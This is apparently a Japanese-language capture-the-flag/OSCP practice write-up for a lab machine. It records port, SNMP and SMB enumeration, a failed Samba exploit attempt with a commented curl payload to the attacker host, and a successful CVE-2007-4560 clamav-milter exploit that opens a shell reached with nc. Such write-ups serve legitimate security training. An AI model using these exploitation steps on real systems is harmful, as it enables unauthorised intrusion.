# ClamAV

clamav-milter
sendmail

cve-2007-4560
https://github.com/strikoder/sendmail-clamav-exploit-CVE-2007-4560

## Recon

```
└─$ rustscan -a $R --ulimit 5000 -- -sV
PORT      STATE SERVICE     REASON         VERSION
22/tcp    open  ssh         syn-ack ttl 61 OpenSSH 3.8.1p1 Debian 8.sarge.6 (protocol 2.0)
25/tcp    open  smtp        syn-ack ttl 61 Sendmail 8.13.4/8.13.4/Debian-3sarge3
80/tcp    open  http        syn-ack ttl 61 Apache httpd 1.3.33 ((Debian GNU/Linux))
139/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
199/tcp   open  smux        syn-ack ttl 61 Linux SNMP multiplexer
445/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
60000/tcp open  ssh         syn-ack ttl 61 OpenSSH 3.8.1p1 Debian 8.sarge.6 (protocol 2.0)
```

80にブラウザでアクセスすると

```
01101001 01100110 01111001 01101111 01110101 01100100 01101111 01101110 01110100 01110000 01110111 01101110 01101101 01100101 01110101 01110010 01100001 01101110 00110000 0011 0000 01100010
```
ASCII文字に変換すると: ifyoudontpwnmeuran00b ("if you don't pwn me ur a n00b" 😏)
意味なし
80ポートのベクトルは一旦スキップ

```
└─$ snmpwalk -v1 -c public $R 1.3.6.1.2.1.1
iso.3.6.1.2.1.1.1.0 = STRING: "Linux 0xbabe.local 2.6.8-4-386 #1 Wed Feb 20 06:15:54 UTC 2008 i686"
iso.3.6.1.2.1.1.2.0 = OID: iso.3.6.1.4.1.8072.3.2.10
iso.3.6.1.2.1.1.3.0 = Timeticks: (86206) 0:14:22.06
iso.3.6.1.2.1.1.4.0 = STRING: "Root <root@localhost> (configure /etc/snmp/snmpd.local.conf)"
iso.3.6.1.2.1.1.5.0 = STRING: "0xbabe.local"
iso.3.6.1.2.1.1.6.0 = STRING: "Unknown (configure /etc/snmp/snmpd.local.conf)"
iso.3.6.1.2.1.1.8.0 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.2.1 = OID: iso.3.6.1.2.1.31
iso.3.6.1.2.1.1.9.1.2.2 = OID: iso.3.6.1.6.3.1
iso.3.6.1.2.1.1.9.1.2.3 = OID: iso.3.6.1.2.1.49
iso.3.6.1.2.1.1.9.1.2.4 = OID: iso.3.6.1.2.1.4
iso.3.6.1.2.1.1.9.1.2.5 = OID: iso.3.6.1.2.1.50
iso.3.6.1.2.1.1.9.1.2.6 = OID: iso.3.6.1.6.3.16.2.2.1
iso.3.6.1.2.1.1.9.1.2.7 = OID: iso.3.6.1.6.3.10.3.1.1
iso.3.6.1.2.1.1.9.1.2.8 = OID: iso.3.6.1.6.3.11.3.1.1
iso.3.6.1.2.1.1.9.1.2.9 = OID: iso.3.6.1.6.3.15.2.1.1
iso.3.6.1.2.1.1.9.1.3.1 = STRING: "The MIB module to describe generic objects for network interface sub-layers"
iso.3.6.1.2.1.1.9.1.3.2 = STRING: "The MIB module for SNMPv2 entities"
iso.3.6.1.2.1.1.9.1.3.3 = STRING: "The MIB module for managing TCP implementations"
iso.3.6.1.2.1.1.9.1.3.4 = STRING: "The MIB module for managing IP and ICMP implementations"
iso.3.6.1.2.1.1.9.1.3.5 = STRING: "The MIB module for managing UDP implementations"
iso.3.6.1.2.1.1.9.1.3.6 = STRING: "View-based Access Control Model for SNMP."
iso.3.6.1.2.1.1.9.1.3.7 = STRING: "The SNMP Management Architecture MIB."
iso.3.6.1.2.1.1.9.1.3.8 = STRING: "The MIB for Message Processing and Dispatching."
iso.3.6.1.2.1.1.9.1.3.9 = STRING: "The management information definitions for the SNMP User-based Security Model."
iso.3.6.1.2.1.1.9.1.4.1 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.2 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.3 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.4 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.5 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.6 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.7 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.8 = Timeticks: (0) 0:00:00.00
iso.3.6.1.2.1.1.9.1.4.9 = Timeticks: (0) 0:00:00.00
```


● enum4linux結果まとめ

  重要な発見

  ┌──────────────┬──────────────────────────────┐
  │     項目     │              値              │
  ├──────────────┼──────────────────────────────┤
  │ ホスト名     │ 0XBABE                       │
  ├────────────────────┼───────────────────────────────────────┤
  │ Samba              │ 3.0.14a-Debian (2007年頃のバージョン) │
  ├────────────────────┼───────────────────────────────────────┤
  │ ユーザー           │ ryu                                   │
  ├────────────────────┼───────────────────────────────────────┤
  │ パスワードポリシー │ 最小5文字、複雑性なし                 │
  ├────────────────────┼───────────────────────────────────────┤
  │ Null Session       │ 有効                                  │
  └────────────────────┴───────────────────────────────────────┘

```
└─$   nmap --script smb-vuln* -p 139,445 $R
Starting Nmap 7.95 ( https://nmap.org ) at 2026-05-21 11:28 JST
Nmap scan report for 192.168.238.42
Host is up (0.072s latency).

PORT    STATE SERVICE
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Host script results:
|_smb-vuln-regsvc-dos: ERROR: Script execution failed (use -d to debug)
|_smb-vuln-ms10-054: false
|_smb-vuln-ms10-061: false
```

CVE-2007-2447を試すが、何もリバースされない。
/home/banister/projects/oscp/pg-plactice/ClamAV/usermap_script.py

以下の様に、ミニマムなRCEも試したが、curlが入ってないのか、80のアウトバウンドが許可されていないのか、kaliのhttp serverにもアクセスが来ない。
# payload = 'curl http://' + lhost +  '/hogemo'



```
┌──(banister㉿Tinkpad)-[~/projects/oscp/pg-plactice/ClamAV]
└─$ snmpwalk -v1 -c public $R -t 10 -r 3 1.3.6.1.2.1.25.4.2.1.4
iso.3.6.1.2.1.25.4.2.1.4.1 = STRING: "init [2]"
iso.3.6.1.2.1.25.4.2.1.4.2 = STRING: "ksoftirqd/0"
iso.3.6.1.2.1.25.4.2.1.4.3 = STRING: "events/0"
iso.3.6.1.2.1.25.4.2.1.4.4 = STRING: "khelper"
iso.3.6.1.2.1.25.4.2.1.4.5 = STRING: "kacpid"
iso.3.6.1.2.1.25.4.2.1.4.99 = STRING: "kblockd/0"
iso.3.6.1.2.1.25.4.2.1.4.109 = STRING: "pdflush"
iso.3.6.1.2.1.25.4.2.1.4.110 = STRING: "pdflush"
iso.3.6.1.2.1.25.4.2.1.4.111 = STRING: "kswapd0"
iso.3.6.1.2.1.25.4.2.1.4.112 = STRING: "aio/0"
iso.3.6.1.2.1.25.4.2.1.4.255 = STRING: "kseriod"
iso.3.6.1.2.1.25.4.2.1.4.276 = STRING: "scsi_eh_0"
iso.3.6.1.2.1.25.4.2.1.4.284 = STRING: "khubd"
iso.3.6.1.2.1.25.4.2.1.4.348 = STRING: "shpchpd_event"
iso.3.6.1.2.1.25.4.2.1.4.380 = STRING: "kjournald"
iso.3.6.1.2.1.25.4.2.1.4.935 = STRING: "vmmemctl"
iso.3.6.1.2.1.25.4.2.1.4.1177 = STRING: "/usr/sbin/vmtoolsd"
iso.3.6.1.2.1.25.4.2.1.4.3768 = STRING: "/sbin/syslogd"
iso.3.6.1.2.1.25.4.2.1.4.3771 = STRING: "/sbin/klogd"
iso.3.6.1.2.1.25.4.2.1.4.3775 = STRING: "/usr/local/sbin/clamd"
iso.3.6.1.2.1.25.4.2.1.4.3778 = STRING: "/usr/local/sbin/clamav-milter"
iso.3.6.1.2.1.25.4.2.1.4.3787 = STRING: "/usr/sbin/inetd"
iso.3.6.1.2.1.25.4.2.1.4.3791 = STRING: "/usr/sbin/nmbd"
iso.3.6.1.2.1.25.4.2.1.4.3793 = STRING: "/usr/sbin/smbd"
iso.3.6.1.2.1.25.4.2.1.4.3796 = STRING: "/usr/sbin/smbd"
iso.3.6.1.2.1.25.4.2.1.4.3798 = STRING: "/usr/sbin/snmpd"
iso.3.6.1.2.1.25.4.2.1.4.3804 = STRING: "/usr/sbin/sshd"
iso.3.6.1.2.1.25.4.2.1.4.3882 = STRING: "sendmail: MTA: accepting connections"
iso.3.6.1.2.1.25.4.2.1.4.3899 = STRING: "/usr/sbin/atd"
iso.3.6.1.2.1.25.4.2.1.4.3902 = STRING: "/usr/sbin/cron"
iso.3.6.1.2.1.25.4.2.1.4.3909 = STRING: "/usr/sbin/apache"
iso.3.6.1.2.1.25.4.2.1.4.3925 = STRING: "/sbin/getty"
iso.3.6.1.2.1.25.4.2.1.4.3931 = STRING: "/sbin/getty"
iso.3.6.1.2.1.25.4.2.1.4.3932 = STRING: "/sbin/getty"
iso.3.6.1.2.1.25.4.2.1.4.3933 = STRING: "/sbin/getty"
iso.3.6.1.2.1.25.4.2.1.4.3934 = STRING: "/sbin/getty"
iso.3.6.1.2.1.25.4.2.1.4.3935 = STRING: "/sbin/getty"
iso.3.6.1.2.1.25.4.2.1.4.3985 = STRING: "/usr/sbin/apache"
iso.3.6.1.2.1.25.4.2.1.4.3986 = STRING: "/usr/sbin/apache"
iso.3.6.1.2.1.25.4.2.1.4.3987 = STRING: "/usr/sbin/apache"
iso.3.6.1.2.1.25.4.2.1.4.3988 = STRING: "/usr/sbin/apache"
iso.3.6.1.2.1.25.4.2.1.4.3989 = STRING: "/usr/sbin/apache"
                                                                                                                                                           
┌──(banister㉿Tinkpad)-[~/projects/oscp/pg-plactice/ClamAV]
└─$ snmpwalk -v1 -c public $R -t 10 -r 3 1.3.6.1.2.1.25.4.2.1.5
iso.3.6.1.2.1.25.4.2.1.5.1 = ""
iso.3.6.1.2.1.25.4.2.1.5.2 = ""
iso.3.6.1.2.1.25.4.2.1.5.3 = ""
iso.3.6.1.2.1.25.4.2.1.5.4 = ""
iso.3.6.1.2.1.25.4.2.1.5.5 = ""
iso.3.6.1.2.1.25.4.2.1.5.99 = ""
iso.3.6.1.2.1.25.4.2.1.5.109 = ""
iso.3.6.1.2.1.25.4.2.1.5.110 = ""
iso.3.6.1.2.1.25.4.2.1.5.111 = ""
iso.3.6.1.2.1.25.4.2.1.5.112 = ""
iso.3.6.1.2.1.25.4.2.1.5.255 = ""
iso.3.6.1.2.1.25.4.2.1.5.276 = ""
iso.3.6.1.2.1.25.4.2.1.5.284 = ""
iso.3.6.1.2.1.25.4.2.1.5.348 = ""
iso.3.6.1.2.1.25.4.2.1.5.380 = ""
iso.3.6.1.2.1.25.4.2.1.5.935 = ""
iso.3.6.1.2.1.25.4.2.1.5.1177 = ""
iso.3.6.1.2.1.25.4.2.1.5.3768 = ""
iso.3.6.1.2.1.25.4.2.1.5.3771 = ""
iso.3.6.1.2.1.25.4.2.1.5.3775 = ""
iso.3.6.1.2.1.25.4.2.1.5.3778 = STRING: "--black-hole-mode -l -o -q /var/run/clamav/clamav-milter.ctl"
iso.3.6.1.2.1.25.4.2.1.5.3787 = ""
iso.3.6.1.2.1.25.4.2.1.5.3791 = STRING: "-D"
iso.3.6.1.2.1.25.4.2.1.5.3793 = STRING: "-D"
iso.3.6.1.2.1.25.4.2.1.5.3796 = STRING: "-D"
iso.3.6.1.2.1.25.4.2.1.5.3798 = STRING: "-Lsd -Lf /dev/null -p /var/run/snmpd.pid"
iso.3.6.1.2.1.25.4.2.1.5.3804 = ""
iso.3.6.1.2.1.25.4.2.1.5.3882 = ""
iso.3.6.1.2.1.25.4.2.1.5.3899 = ""
iso.3.6.1.2.1.25.4.2.1.5.3902 = ""
iso.3.6.1.2.1.25.4.2.1.5.3909 = ""
iso.3.6.1.2.1.25.4.2.1.5.3925 = STRING: "38400 tty1"
iso.3.6.1.2.1.25.4.2.1.5.3931 = STRING: "38400 tty2"
iso.3.6.1.2.1.25.4.2.1.5.3932 = STRING: "38400 tty3"
iso.3.6.1.2.1.25.4.2.1.5.3933 = STRING: "38400 tty4"
iso.3.6.1.2.1.25.4.2.1.5.3934 = STRING: "38400 tty5"
iso.3.6.1.2.1.25.4.2.1.5.3935 = STRING: "38400 tty6"
iso.3.6.1.2.1.25.4.2.1.5.3985 = ""
iso.3.6.1.2.1.25.4.2.1.5.3986 = ""
iso.3.6.1.2.1.25.4.2.1.5.3987 = ""
iso.3.6.1.2.1.25.4.2.1.5.3988 = ""
iso.3.6.1.2.1.25.4.2.1.5.3989 = ""
```

ClamAVとSendmailで、Mailfilterをやっている
```
Sendmail 8.13.4/8.13.4/Debian-3sarge3
/usr/local/sbin/clamav-milter "--black-hole-mode -l -o -q /var/run/clamav/clamav-milter.ctl"
```

みつかった記事
https://nvd.nist.gov/vuln/detail/CVE-2007-4560

```
clamav-milter in ClamAV before 0.91.2, when run in black hole mode, allows remote attackers to execute arbitrary commands via shell metacharacters that are used in a certain popen call, involving the "recipient field of sendmail."
```

## Exploit

以下を試す

https://github.com/strikoder/sendmail-clamav-exploit-CVE-2007-4560

```
└─$ python ./sendmail-clamav_exploit.py $R 
[*] Targeting: 192.168.238.42
[*] Connecting to port 25...
[+] Connected: 220 localhost.localdomain ESMTP Sendmail 8.13.4/8.13.4/Debian-3sarge3; Fri, 22 May 2026 23:34:48 -0400; (No UCE/UBE) logging access from: [1
92.168.45.181](FAIL)-[192.168.45.181]
[*] Injecting payloads...
[+] Exploit delivered!

Connect with: nc 192.168.238.42 1001
Then run: bash -i
                                                                                                                                                           
┌──(banister㉿Tinkpad)-[~/projects/oscp/pg-plactice/ClamAV]
└─$ nmap -p1001 $R   
Starting Nmap 7.95 ( https://nmap.org ) at 2026-05-23 08:35 JST
Nmap scan report for 192.168.238.42
Host is up (0.072s latency).

PORT     STATE SERVICE
1001/tcp open  webpush

Nmap done: 1 IP address (1 host up) scanned in 0.28 seconds
                                                                                                                                                           
┌──(banister㉿Tinkpad)-[~/projects/oscp/pg-plactice/ClamAV]
└─$ nc $R 1001
ls
bin
boot
cdrom
dev
etc
home
initrd
initrd.img
```

フラグ取ってクリア


## Tag
ClamAV,milter,,mail,filter,cve-2007-4560
